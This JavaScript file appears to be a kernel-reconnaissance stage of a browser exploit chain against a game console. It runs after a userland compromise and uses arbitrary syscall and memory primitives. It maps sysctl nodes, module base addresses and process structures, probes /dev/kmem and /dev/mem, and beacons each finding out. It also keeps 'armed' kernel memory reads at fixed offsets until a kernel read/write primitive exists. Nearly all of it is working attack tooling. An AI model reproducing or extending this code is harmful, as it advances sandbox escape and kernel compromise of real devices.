//#region Kernel Recon — syscall-surface experiment (read-only, fault-guarded)
// Runs after the userland verdict is settled. Every probe is a syscall: a bad
// pointer or missing node returns an errno instead of crashing WebContent, so
// the experiment cannot fault the chain the way raw memory reads would.
// Beacon tags: KRECON-* one line per finding, flushed after every phase.
// Nothing in here writes anywhere: sysctl reads only, O_RDONLY opens that are
// closed immediately, directory listings. The three kernel reads the Ziggy
// Discord asked for stay ARMED — they need a kernel R/W primitive to run.

const KRECON_SUBNODES = 48; // KERN_PROC subnodes to map
const KRECON_TOPLEVEL = 32; // sysctl top-level nodes to map
const KRECON_KERNSUB = 64; // CTL_KERN second-level nodes to map

function krecon_errno(result) {
  const signed = Number(BigInt.asIntN(64, to_bigint(result)));
  return signed < 0 ? -signed : 0;
}

function krecon_ename(errno) {
  const names = { 1: 'EPERM', 2: 'ENOENT', 9: 'EBADF', 12: 'ENOMEM', 13: 'EACCES', 14: 'EFAULT', 22: 'EINVAL', 34: 'ERANGE', 78: 'ENOSYS' };
  return names[errno] || 'e' + errno;
}

function krecon_hex(addr, length) {
  const offset = stage_offset(to_number(addr), length);
  let out = '';
  for (let i = 0; i < length; i++) {
    out += stage_view.getUint8(offset + i).toString(16).padStart(2, '0');
    if (i % 4 === 3) out += ' ';
  }
  return out.trimEnd();
}

// Caller must run inside with_arena and consume buf before the next malloc.
// Probe pass uses old=NULL (size discovery, always safe); read pass caps the
// buffer at buf_size — an undersized buffer returns ENOMEM, never a crash.
function krecon_sysctl(mib_values, buf_size) {
  const mib = malloc(mib_values.length * 4);
  for (let i = 0; i < mib_values.length; i++) write32(mib + i * 4, mib_values[i]);
  const size = malloc(8);

  const probe = native_syscall(SYSCALL.sysctl, [mib, mib_values.length, 0, size, 0, 0]);
  const errno = krecon_errno(probe);
  if (errno) return { ok: false, errno: errno, size: 0, buf: 0, length: 0 };

  const total = Number(read64(size));
  if (!buf_size) return { ok: true, errno: 0, size: total, buf: 0, length: 0 };

  const length = Math.min(total || buf_size, buf_size);
  const buf = malloc(length);
  write64(size, length);
  const result = native_syscall(SYSCALL.sysctl, [mib, mib_values.length, buf, size, 0, 0]);
  const read_errno = krecon_errno(result);
  if (read_errno) return { ok: false, errno: read_errno, size: total, buf: 0, length: 0 };
  return { ok: true, errno: 0, size: total, buf: buf, length: Number(read64(size)) };
}

function krecon_map_node(prefix, mib_values) {
  const probe = krecon_sysctl(mib_values, 0);
  if (probe.ok) return prefix + ':' + probe.size;
  if (probe.errno !== 2 && probe.errno !== 22 && probe.errno !== 78) return prefix + '!' + krecon_ename(probe.errno);
  return null; // ENOENT/EINVAL/ENOSYS = node absent, not worth a line
}

//#region phases
function krecon_phase_env() {
  const pid = Number(native_syscall(SYSCALL.getpid, []));
  const uid = Number(native_syscall(SYSCALL.getuid, []));
  const sandboxed = Number(native_syscall(SYSCALL.is_in_sandbox, []));

  let fw = 'unknown';
  try { fw = get_fwversion() || 'unknown'; } catch (error) {}
  let title = 'unknown';
  try { title = get_title_id() || 'unknown'; } catch (error) {}

  beacon('KRECON-ENV', `fw=${fw}|fwtag=${FW_VERSION}|pid=${pid}|uid=${uid}|sandbox=${sandboxed}|title=${title.slice(0, 32)}`);
}

function krecon_phase_modules() {
  with_arena(() => {
    const list_fn = dlsym(LIBKERNEL_HANDLE, 'sceKernelGetModuleListInternal');
    const info_fn = dlsym(LIBKERNEL_HANDLE, 'sceKernelGetModuleInfo');

    const handles = malloc(4 * 0x300);
    const count = malloc(8);
    const info = malloc(0x160);
    const zero = new Uint8Array(0x160);

    if (native_call(list_fn, [handles, 0x300, count]) !== 0n) {
      beacon('KRECON-MODS', 'module list unavailable');
      return;
    }

    const total = Math.min(Number(read64(count)), 0x300);
    let line = '';
    let seen = 0;
    for (let i = 0; i < total; i++) {
      const handle = read32(handles + i * 4);
      write_buffer(info, zero);
      write64(info, 0x160);
      if (native_call(info_fn, [handle, info]) !== 0n) continue;

      const name = read_string(info + 8).slice(0, 24);
      const base = to_hex(read64(info + 0x108));
      line += `${name}@${base} `;
      if (++seen % 6 === 0) {
        beacon('KRECON-MODS', line.trimEnd());
        line = '';
      }
    }
    if (line.trim()) beacon('KRECON-MODS', line.trimEnd());
  });
}

function krecon_phase_sysctl_tree() {
  with_arena(() => {
    const top = [];
    for (let node = 0; node < KRECON_TOPLEVEL; node++) {
      const entry = krecon_map_node('' + node, [node]);
      if (entry) top.push(entry);
    }
    beacon('KRECON-SC', top.join('|'));

    const kern = [];
    for (let k = 1; k <= KRECON_KERNSUB; k++) {
      const entry = krecon_map_node('' + k, [1, k]);
      if (entry) kern.push(entry);
    }
    beacon('KRECON-KERN', kern.join('|'));

    // Strings straight out of kernel memory — the build string from
    // kern.version is FW verification evidence with zero kernel R/W.
    let strings = '';
    const text_nodes = [[1, 1, 'ostype'], [1, 2, 'osrelease'], [1, 4, 'version']];
    for (const [a, b, name] of text_nodes) {
      try {
        const read = krecon_sysctl([a, b], 0x200);
        const value = read.ok ? read_string(read.buf).slice(0, 240) : 'errno=' + krecon_ename(read.errno);
        strings += `${name}=${value} `;
      } catch (error) {
        strings += `${name}=EXC `;
      }
    }
    try {
      const revision = krecon_sysctl([1, 3], 8);
      strings += 'osrevision=' + (revision.ok ? String(read32(revision.buf)) : 'errno=' + krecon_ename(revision.errno));
    } catch (error) {
      strings += 'osrevision=EXC';
    }
    beacon('KRECON-KSTR', strings.trimEnd());

    // boottime: proves struct-valued nodes read back intact
    try {
      const boottime = krecon_sysctl([1, 21], 16);
      const value = boottime.ok ? krecon_hex(boottime.buf, 16) : 'errno=' + krecon_ename(boottime.errno);
      beacon('KRECON-KSTR', 'boottime=' + value);
    } catch (error) {
      beacon('KRECON-KSTR', 'boottime=EXC');
    }
  });
}

function krecon_phase_proc() {
  with_arena(() => {
    const pid = Number(native_syscall(SYSCALL.getpid, []));

    // KERN_PROC subnode map against pid 0 (swapper exists on every boot)
    const sub = [];
    for (let x = 0; x < KRECON_SUBNODES; x++) {
      const entry = krecon_map_node('' + x, [1, 14, x, 0]);
      if (entry) sub.push(entry);
    }
    beacon('KRECON-PROC', sub.join('|'));

    // KERN_PROC_ALL: a real kernel proc-structure read if retail allows it
    const all = krecon_sysctl([1, 14, 0], 0x1000);
    if (all.ok) {
      beacon('KRECON-PROCALL', `size=${all.size}|entries~${Math.floor(all.size / 0x540)}|first64=${krecon_hex(all.buf, 64)}`);
    } else {
      beacon('KRECON-PROCALL', `errno=${all.errno} (${krecon_ename(all.errno)})`);
    }

    // our own kinfo_proc: raw layout reference for the struct-offset work
    const self = krecon_sysctl([1, 14, 1, pid], 0x600);
    if (self.ok) {
      beacon('KRECON-KINFO', `size=${self.size}|first96=${krecon_hex(self.buf, 96)}`);
    } else {
      beacon('KRECON-KINFO', `errno=${self.errno} (${krecon_ename(self.errno)})`);
    }
  });
}

function krecon_phase_dev() {
  with_arena(() => {
    const path = alloc_string('/dev');
    const fd = native_syscall(SYSCALL.open, [path, O_RDONLY]);
    if (fd < 0n) {
      beacon('KRECON-DEV', `opendir errno=${krecon_errno(fd)} (${krecon_ename(krecon_errno(fd))})`);
      return;
    }

    const buf = malloc(0x800);
    const count = native_syscall(SYSCALL.getdents, [fd, buf, 0x800]);
    let names = '';
    if (count > 0n) {
      const offset = stage_offset(buf, 0x800);
      let pos = 0;
      let listed = 0;
      const limit = Number(count);
      while (pos + 10 <= limit && listed < 48) {
        const reclen = stage_view.getUint16(offset + pos + 4, true);
        if (!reclen) break;
        const namlen = stage_view.getUint8(offset + pos + 9);
        for (let j = 0; j < namlen; j++) names += String.fromCharCode(stage_view.getUint8(offset + pos + 10 + j));
        names += ' ';
        pos += reclen;
        listed++;
      }
    }
    native_syscall(SYSCALL.close, [fd]);
    beacon('KRECON-DEV', `getdents=${Number(count)}|names=${names.trimEnd().slice(0, 480)}`);
  });

  // kernel-interesting device nodes: open then immediate close, no reads
  let probes = '';
  for (const dev of ['/dev/klog', '/dev/kmem', '/dev/console', '/dev/mem']) {
    try {
      const result = with_arena(() => {
        const fd = native_syscall(SYSCALL.open, [alloc_string(dev), O_RDONLY]);
        if (fd >= 0n) {
          native_syscall(SYSCALL.close, [fd]);
          return 'OPENED';
        }
        return krecon_ename(krecon_errno(fd));
      });
      probes += `${dev}=${result} `;
    } catch (error) {
      probes += `${dev}=EXC `;
    }
  }
  beacon('KRECON-DEVPROBE', probes.trimEnd());
}
//#endregion

async function kernel_recon() {
  const phases = [krecon_phase_env, krecon_phase_modules, krecon_phase_sysctl_tree, krecon_phase_proc, krecon_phase_dev];
  let completed = 0;

  for (const phase of phases) {
    try {
      phase();
      completed++;
    } catch (error) {
      beacon('KRECON-FAIL', `${phase.name}: ${String((error && error.message) || error).slice(0, 120)}`);
    }
    flush_beacons();
    await nanosleep(20000000); // 20 ms between phases so beacons don't drop
  }

  // The three kernel reads the Ziggy Discord asked for. Fault-guarded in
  // design, but they read kernel memory — blocked until a kernel R/W
  // primitive exists (four-write verification first, then the primitive).
  beacon('KRECON-ASKS', 'status=armed|primitive=none|reads=image-base:64B,DATA_BASE+0xDA3E0:0x100,ALLPROC+0x28D9EA0:8B');
  beacon('KRECON-DONE', `phases=${completed}/${phases.length}|fw=${FW_VERSION}`);
  flush_beacons();
}
//#endregion
